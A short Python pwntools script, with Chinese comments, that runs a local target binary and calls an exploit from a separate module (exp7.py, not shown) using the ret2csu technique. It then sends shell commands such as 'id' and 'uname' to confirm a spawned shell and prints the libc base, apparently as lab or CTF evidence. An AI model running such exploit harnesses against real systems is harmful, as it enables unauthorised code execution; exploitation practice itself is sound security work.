#!/usr/bin/env python3
"""非交互式验证 ret2csu 利用, 输出可直接作为证据保存。

用法: 在本目录执行 python3 verify.py
依赖: exp7.py
"""

import sys
import time

from pwn import *

import exp7


def main():
    p = process(exp7.BINARY)
    base = exp7.exploit(p)
    # 稍等 system 启动子 shell。
    time.sleep(0.4)
    p.sendline(b'echo PWNED; id; uname -m; pwd; exit')
    out = p.recvrepeat(2)
    sys.stdout.write(out.decode('utf-8', 'replace'))
    ok = b'PWNED' in out and b'uid=' in out
    print(f'\n[verify] libc_base = {base:#x}, result = {"OK" if ok else "FAILED"}')
    return 0 if ok else 1


if __name__ == '__main__':
    sys.exit(main())
